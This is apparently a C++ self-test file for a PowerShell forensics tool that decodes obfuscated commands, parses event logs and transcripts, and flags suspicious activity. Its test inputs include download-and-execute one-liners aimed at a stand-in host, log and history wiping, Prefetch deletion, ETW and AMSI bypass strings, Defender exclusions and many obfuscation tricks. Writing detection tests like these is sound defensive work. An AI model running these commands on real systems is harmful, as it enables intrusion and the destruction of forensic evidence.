// Checks for src/core.  g++ -std=c++17 tests/selftest.cpp src/core/*.cpp -o selftest && ./selftest
#include "../src/core/records.hpp"
#include <cstdio>
using namespace ps;
static int fails = 0;
#define CHECK(c) do { if (!(c)) { printf("FAIL line %d: %s\n", __LINE__, #c); fails++; } } while (0)

static bool contains(const std::string& s, const std::string& x) { return s.find(x) != std::string::npos; }
static bool hidden(const std::string& text, const std::string& want) { for (auto& l : decodeAll(text)) if (contains(lower(l.text), lower(want))) return true; return false; }
static Record on(const std::string& t, Source s = Source::History) { Record r; r.source = s; r.text = t; analyse(r); return r; }
static bool finds(const std::string& t, const std::string& f) { for (auto& x : on(t).findings) if (contains(x.text, f)) return true; return false; }
static std::string b64(const std::string& s) {
    static const char* A = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; std::string o;
    for (size_t i = 0; i < s.size(); i += 3) {
        uint32_t v = 0; for (int k = 0; k < 3; k++) v = v << 8 | (i + k < s.size() ? (unsigned char)s[i + k] : 0);
        for (int k = 0; k < 4; k++) o += i + k > s.size() ? '=' : A[v >> (18 - 6 * k) & 63];
    }
    return o;
}
static std::string wide(const std::string& s) { std::string o; for (char c : s) { o += c; o += '\0'; } return o; }

static void decoding() {
    std::string cmd = "iex (New-Object Net.WebClient).DownloadString('http://x.test/a')";
    for (const char* sw : { "-EncodedCommand", "-enc", "-e", "-ec", "/enc", "-EnC", "\xE2\x80\x93" "enc" }) CHECK(hidden(std::string("powershell -nop ") + sw + " " + b64(wide(cmd)), cmd));
    CHECK(hidden("powershell -enc " + b64(wide("powershell -enc " + b64(wide(cmd)))), cmd));           // two layers
    CHECK(hidden("iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + b64(cmd) + "')))", cmd));
    CHECK(hidden("$a = 'aW'+'V4IChO'+'ZXct'+'T2Jq'+'ZWN0IE5ldC5XZWJDbGllbnQp'; [Convert]::FromBase64String($a)", "iex (New-Object Net.WebClient)"));
    CHECK(hidden("& ('{1}{0}' -f 'ex','i') 1", "'iex'"));
    CHECK(hidden("I`E`X 1", "IEX 1"));
    CHECK(hidden("&([char]105+[char]101+[char]0x78) 1", "'iex'"));
    CHECK(hidden("& ([char[]](73,69,88) -join '') 1", "'IEX'"));
    CHECK(hidden("& (-join (73,69,88 | % { [char]$_ })) 1", "IEX"));
    CHECK(hidden("& ([string]::join('', [char[]](73,69,88))) 1", "'IEX'"));
    CHECK(hidden("& ('iZZex'.Replace('ZZ','')) 1", "'iex'"));
    CHECK(hidden("& ('iZZex' -replace 'ZZ','') 1", "'iex'"));
    CHECK(hidden("cmd /c p^o^w^e^r^s^h^e^l^l -c dir", "powershell"));
    CHECK(hidden("$x='\\x69\\x65\\x78\\x20\\x31'", "iex 1"));
    // gzip and raw deflate made with zlib from "Remove-Item C:\\Windows\\Prefetch\\* -Force\n" x 3
    const char* gz = "H4sIAAAAAAAC/wtKzc0vS9X1LEnNVXC2ignPzEvJLy+OCShKTUstSc6I0VLQdcsvSk7lCqK6QgDUuofkewAAAA=="; const char* df = "C0rNzS9L1fUsSc1VcLaKCc/MS8kvL44JKEpNSy1JzojRUtB1yy9KTuUKorpCAA==";
    CHECK(hidden(std::string("[Convert]::FromBase64String('") + gz + "')", "Prefetch"));
    CHECK(hidden(std::string("New-Object IO.Compression.DeflateStream([Convert]::FromBase64String('") + df + "'))", "Prefetch"));
    // ordinary text stays as it is
    for (const char* t : { "Get-ChildItem C:\\Users | Where-Object { $_.Length -gt 5 }", "foo('a')", "\"a`tb\"", "'it''s'", "@'\nline 'x'\n'@", "$a[0] + 'b'", "git commit -m \"x\" -e", "'a' + 'b'", "1,2,3 | % { $_ }" }) CHECK(decodeAll(t).empty());
    CHECK(simplify("Get-Item 'a' # note\n$b").text == "Get-Item 'a' # note\n$b");
    // a payload that unpacks itself forever must end
    std::string bomb = "'{0}{0}{0}{0}{0}{0}{0}{0}'"; for (int i = 0; i < 30; i++) bomb = "('{0}{0}{0}{0}' -f " + bomb + ")";
    CHECK(simplify(bomb).text.size() < (64u << 20));
    for (const char* t : { "'", "\"", "@'", "@'\n", "[char", "[char]", "[char[]]", "<#", "$", "${", "`", "-", "-join", "'{0}' -f", "'a'+", "[char[]]@(1", "\xE2\x80", "0x", "(((", "'{99999999999}' -f 'a'" }) { decodeAll(t); on(t); }
}

static void events() {
    EventCollector c;
    auto xml = [](int id, const std::string& data, const char* time, int level = 5) {
        return "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-PowerShell' Guid='{a0c1853b}'/><EventID>" + std::to_string(id) +
               "</EventID><Version>1</Version><Level>" + std::to_string(level) + "</Level><TimeCreated SystemTime='" + time + "'/><Correlation/><Execution ProcessID='4242' ThreadID='1'/><Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>PC</Computer><Security UserID='S-1-5-21-1'/></System><EventData>" + data + "</EventData></Event>";
    };
    auto part = [](int n, int of, const std::string& t, const std::string& id) { return "<Data Name='MessageNumber'>" + std::to_string(n) + "</Data><Data Name='MessageTotal'>" + std::to_string(of) + "</Data><Data Name='ScriptBlockText'>" + t + "</Data><Data Name='ScriptBlockId'>" + id + "</Data><Data Name='Path'></Data>"; };
    c.add(parseEvent(xml(4104, part(2, 3, "two ", "A"), "2026-12-25T01:39:01.0000000Z")));
    c.add(parseEvent(xml(4104, part(3, 3, "&lt;three&gt; &amp; &#xD;&#xA;", "A"), "2026-12-25T01:39:02.0000000Z", 3)));
    c.add(parseEvent(xml(4104, part(1, 3, "one ", "A"), "2026-12-25T01:39:00.1234567Z")));
    c.add(parseEvent(xml(4104, part(2, 3, "middle", "B"), "2026-12-25T01:39:00.0Z")));
    std::string ctx = "        Severity = Informational&#13;&#10;        Host Name = ConsoleHost&#13;&#10;        Host Version = 5.1&#13;&#10;        Host ID = x&#13;&#10;        Host Application = powershell.exe -nop&#13;&#10;        Engine Version = 5.1&#13;&#10;        Runspace ID = y&#13;&#10;        Pipeline ID = 1&#13;&#10;        Command Name = Get-Item&#13;&#10;        Command Type = Cmdlet&#13;&#10;        Script Name = C:\\a.ps1&#13;&#10;        Command Path = &#13;&#10;        Sequence Number = 16&#13;&#10;        User = PC\\nors&#13;&#10;        Connected User = &#13;&#10;        Shell ID = Microsoft.PowerShell&#13;&#10;";
    c.add(parseEvent(xml(4103, "<Data Name='ContextInfo'>" + ctx + "</Data><Data Name='UserData'></Data><Data Name='Payload'>CommandInvocation(Get-Item): \"Get-Item\"&#13;&#10;ParameterBinding(Get-Item): name=\"Path\"; value=\"C:\\x\"&#13;&#10;CommandInvocation(Out-Default): \"Out-Default\"&#13;&#10;</Data>", "2026-12-25T01:40:00Z")));
    std::string eng = "\tNewEngineState=Available&#13;&#10;&#13;&#10;\tHostName=ConsoleHost&#13;&#10;\tHostId=h1&#13;&#10;\tHostApplication=powershell -version 2&#13;&#10;\tEngineVersion=2.0&#13;&#10;";
    c.add(parseEvent(xml(400, "<Data>Available</Data><Data>None</Data><Data>" + eng + "</Data>", "2026-12-25T01:41:00Z")));
    c.add(parseEvent(xml(403, "<Data>Stopped</Data><Data>Available</Data><Data>" + eng + "</Data>", "2026-12-25T01:45:00Z")));
    c.add(parseEvent(xml(800, "<Data>dir C:\\</Data><Data>\tUserId=PC\\nors&#13;&#10;\tHostId=h1&#13;&#10;\tHostApplication=powershell&#13;&#10;\tScriptName=&#13;&#10;\tCommandLine=dir C:\\</Data><Data>x</Data>", "2026-12-25T01:42:00Z")));
    EventCollector m;                 // a command line over several lines, seen on a real PC
    m.add(parseEvent(xml(400, "<Data>Available</Data><Data>None</Data><Data>\tHostId=h2&#13;&#10;\tHostApplication=powershell.exe -Command &#13;&#10;$Res = 0&#13;&#10;Write-Host $Res&#13;&#10;\tEngineVersion=5.1&#13;&#10;\tRunspaceId=r&#13;&#10;</Data>", "2026-12-25T01:41:00Z")));
    auto mv = m.finish();
    CHECK(mv.size() == 1 && mv[0].text == "powershell.exe -Command \r\n$Res = 0\r\nWrite-Host $Res" && mv[0].engine == "5.1");
    auto v = c.finish();
    CHECK(v.size() == 5);
    if (v.size() != 5) return;
    CHECK(v[0].text == "one two <three> & \r\n" && v[0].partsFound == 3 && v[0].warned && v[0].pid == "4242");
    CHECK(v[0].time == 134426363401234567ULL);
    CHECK(contains(v[1].text, "[part 1 is missing]") && contains(v[1].text, "last 1 part"));
    CHECK(v[2].source == Source::Start && v[2].ended > v[2].time && v[2].engine == "2.0");
    analyse(v[2]); CHECK(v[2].level() == HIGH);
    CHECK(v[3].text == "Get-Item -Path \"C:\\x\"" && v[3].user == "PC\\nors" && v[3].script == "C:\\a.ps1" && v[3].host == "powershell.exe -nop");
    CHECK(v[4].text == "dir C:\\" && v[4].user == "PC\\nors");
    Event clr = parseEvent("<Event><System><EventID Qualifiers='0'>104</EventID><Channel>System</Channel></System><UserData><LogFileCleared xmlns='x'><SubjectUserName>nors</SubjectUserName><Channel>Windows PowerShell</Channel></LogFileCleared></UserData></Event>");
    CHECK(clr.id == 104 && clr.channel == "System" && clr.get("Channel") == "Windows PowerShell" && clr.get("SubjectUserName") == "nors");
    parseEvent("<"); parseEvent("<Data Name='x"); parseEvent("");
}

static void files() {
    auto h = parseHistory("\xEF\xBB\xBF" "dir\r\nfunction x {`\r\n  1`\r\n}\r\n\r\nexit\r\n", "f", "nors", 77);
    CHECK(h.size() == 3 && h[0].text == "dir" && h[1].text == "function x {\n  1\n}" && h[1].line == 2 && h[2].time == 77 && h[0].time == 0);
    // Turkish Windows: other labels, same form
    std::string t = "**********************\r\nWindows PowerShell transkripti ba\xC5\x9Flang\xC4\xB1\xC3\xA7\r\nBa\xC5\x9Flang\xC4\xB1\xC3\xA7 zaman\xC4\xB1: 20261225043900\r\nKullan\xC4\xB1\x63\xC4\xB1: PC\\nors\r\nRunAs: PC\\nors\r\nMakine: PC (Microsoft Windows NT 10.0.19045.0)\r\nAna: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop\r\nKimlik: 991\r\nPSVersion: 5.1.19041.1\r\n**********************\r\nPS C:\\> whoami\r\npc\\nors\r\n"
        "**********************\r\nKomut: 20261225044000\r\n**********************\r\nPS C:\\Users\\nors> if (1) {\r\n>> dir\r\n>> }\r\n**********************\r\nson\r\nBiti\xC5\x9F: 20261225044500\r\n**********************\r\n";
    CHECK(isTranscript(t) && !isTranscript("dir\n"));
    auto r = parseTranscript(t, "f");
    CHECK(r.size() == 2);
    if (r.size() == 2) { CHECK(r[0].text == "whoami" && r[0].user == "PC\\nors" && r[0].pid == "991" && r[0].engine == "5.1.19041.1"); CHECK(r[1].text == "if (1) {\ndir\n}" && r[1].time - r[0].time == 600000000ULL); }
    Record a = on("x", Source::Script), b = a; a.time = 5; b.time = 9; b.pid = "2";
    auto m = mergeRepeats({ b, a, b }); CHECK(m.size() == 1 && m[0].runs == 3 && m[0].first == 5 && m[0].time == 9 && m[0].pid == "2");
    a.source = b.source = Source::History; CHECK(mergeRepeats({ a, b }).size() == 2);
    CHECK(userFromPath("D:\\C\\Users\\ali veli\\AppData\\x") == "ali veli" && userFromPath("C:\\x").empty());
}

static void findings() {
    CHECK(finds("iwr http://x | iex", "Downloads code and runs it"));
    CHECK(finds("irm https://x.test/run | powershell", "Downloads code and runs it"));
    CHECK(finds("Remove-Item C:\\Windows\\Prefetch\\* -Force", "Prefetch"));
    CHECK(finds("Remove-Item (Get-PSReadlineOption).HistorySavePath", "history file"));
    CHECK(finds("Set-PSReadLineOption -HistorySaveStyle SaveNothing", "Turns off the PowerShell history"));
    CHECK(finds("wevtutil cl \"Windows PowerShell\"", "event log"));
    CHECK(finds("[Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetField('etwProvider','NonPublic,Static')", "ETW"));
    CHECK(!finds("$System_Enabled = 1", "ETW"));
    CHECK(finds("fsutil usn deletejournal /d C:", "journal"));
    CHECK(finds("Add-MpPreference -ExclusionPath C:\\x", "exclusion"));
    CHECK(finds("Stop-Service  DPS", "records activity"));
    CHECK(finds("[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUt'+'ils')", "AMSI"));
    CHECK(finds("powershell -enc " + b64(wide("del C:\\Windows\\Prefetch\\*.pf")), "Prefetch"));
    for (const char* t : { "dir", "cd C:\\Windows\\Prefetch", "Get-Service DPS", "wevtutil el", "npm install", "git rm file", "Get-Content $env:TEMP\\log.txt", "Get-Date", "$rm = 1; $x.del",
                           "Set-Location D:\\recent", "Get-MpPreference", "python -m http.server", "Get-WinEvent -LogName System", "Get-PSReadLineOption", "code ." }) {
        Record r = on(t); if (!r.findings.empty()) { printf("FAIL false finding: %s -> %s\n", t, r.findings[0].text.c_str()); fails++; }
    }
    CHECK(on("Remove-Item a.txt\ncd C:\\Windows\\Prefetch").findings.empty());    // far apart
}
int main() { decoding(); events(); files(); findings(); printf(fails ? "%d FAILED\n" : "all ok\n", fails); return fails != 0; }
